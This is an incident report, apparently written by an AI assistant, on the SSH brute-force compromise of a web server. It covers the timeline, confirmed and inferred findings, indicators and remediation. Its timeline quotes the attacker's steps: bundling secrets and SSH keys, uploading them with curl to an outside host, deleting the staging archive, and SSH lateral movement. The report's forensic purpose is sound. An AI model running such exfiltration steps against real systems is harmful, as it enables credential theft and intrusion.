All 8 claims accepted. Here is the full incident report.

---

# Incident Report — web01 Compromise

## Executive Summary

Ubuntu web server **web01** was compromised on **April 13, 2026 at 02:13 UTC** via SSH brute-force against the `deploy` service account. The attacker exfiltrated application secrets, configuration files, and SSH private keys, then attempted lateral movement to an internal host. No privilege escalation or persistence was established.

## Attack Timeline

| Time (Apr 13) | Event |
|---|---|
| 02:11:00 – 02:13:15 | 46 automated SSH password brute-force attempts against `deploy` from **198.51.100.147** (3-second intervals) |
| 02:13:22 | Successful password login as `deploy` from 198.51.100.147 (auth.log line 271) |
| Post-login | Reconnaissance: `id`, `uname -a`, `cat /etc/passwd`, app directory listing, read `.env` and `known_hosts` |
| Post-login | **Data exfiltration**: bundled `/var/www/shop/.env`, `/var/www/shop/config/`, and `/home/deploy/.ssh/` into `/tmp/.c.tgz`, uploaded via `curl -T` to `http://198.51.100.147:8000/u` |
| Post-login | Anti-forensics: deleted the staging archive (`rm -f /tmp/.c.tgz`) |
| Post-login | **Lateral movement attempt**: `ssh deploy@10.20.0.31` using stolen ED25519 key |
| Post-login | Session closed (`exit`) |

## Findings by Confidence

### CONFIRMED (verified against raw evidence)

1. **Brute-force attack** — 198.51.100.147 made 46 failed password attempts targeting only the `deploy` account. The 3-second cadence indicates an automated tool. *(auth.log lines 225–270)*

2. **Successful compromise** — The same IP authenticated as `deploy` via password at 02:13:22, 7 seconds after the last failure. *(auth.log line 271)*

3. **Data exfiltration** — The attacker archived and uploaded three sensitive targets to their C2 server:
   - `/var/www/shop/.env` — likely contains database credentials, API keys, app secrets
   - `/var/www/shop/config/` — application configuration
   - `/home/deploy/.ssh/` — SSH private keys enabling access to other hosts
   *(deploy .bash_history lines 19–21)*

4. **Host reconnaissance** — The attacker enumerated system identity, users, application layout, environment secrets, and reachable SSH hosts before exfiltrating. *(deploy .bash_history lines 14–18, 22)*

5. **No privilege escalation** — All sudo activity in auth.log belongs to `alice` doing routine admin (apt-get update, log tailing). The attacker never attempted sudo. *(auth.log lines 58, 102, 300, 375)*

6. **Initial access vector** — SSH password brute-force. Password authentication was enabled, making this feasible. *(auth.log lines 225–271)*

### INFERENCE (supported but not fully verifiable from available evidence)

7. **Lateral movement attempted** — `deploy@10.20.0.31` was contacted via SSH with `-o StrictHostKeyChecking=no`. Success cannot be confirmed because the target host's logs are not in evidence. The exfiltrated SSH keys could enable further lateral movement even outside this session. *(deploy .bash_history line 23)*

8. **No persistence installed** — No cron jobs, systemd units, authorized_keys backdoors, new user accounts, or LD_PRELOAD entries were found. However, the evidence filesystem is incomplete (e.g., `/etc/crontab`, `/etc/systemd/`, `/home/deploy/.ssh/authorized_keys` are absent), so absence of persistence cannot be fully confirmed. The session's pattern — recon, grab, move laterally, exit — is consistent with a smash-and-grab with no intent to persist on this host.

## What Was Taken

| Asset | Risk |
|---|---|
| `/var/www/shop/.env` | Database credentials, API keys, encryption keys — full application secret exposure |
| `/var/www/shop/config/` | Application config — may contain additional credentials or internal URLs |
| `/home/deploy/.ssh/` | SSH private keys — enables access to any host that trusts deploy's public key (10.20.0.31 is known, others possible via `known_hosts`) |

## Indicators of Compromise

| IOC | Type | Context |
|---|---|---|
| **198.51.100.147** | IPv4 | Attacker source IP — brute force, login, and C2/exfil endpoint |
| `http://198.51.100.147:8000/u` | URL | Exfiltration upload endpoint |
| **10.20.0.31** | IPv4 (internal) | Lateral movement target |

## Recommendations

1. **Immediate**: Rotate all secrets in `/var/www/shop/.env` (database passwords, API keys, app key)
2. **Immediate**: Revoke and regenerate `deploy`'s SSH keys; audit `authorized_keys` on all hosts that trusted them (especially 10.20.0.31)
3. **Immediate**: Reset `deploy` account password; investigate whether the same password was reused elsewhere
4. **Immediate**: Investigate 10.20.0.31 for compromise using the same forensic approach
5. **Harden**: Disable SSH password authentication — enforce public-key only (`PasswordAuthentication no` in sshd_config)
6. **Harden**: Implement fail2ban or equivalent rate-limiting for SSH
7. **Harden**: Restrict SSH access by source IP (firewall/security group) — the `deploy` account should only need access from internal CIDR ranges
8. **Monitor**: Review all hosts in deploy's `known_hosts` for signs of compromise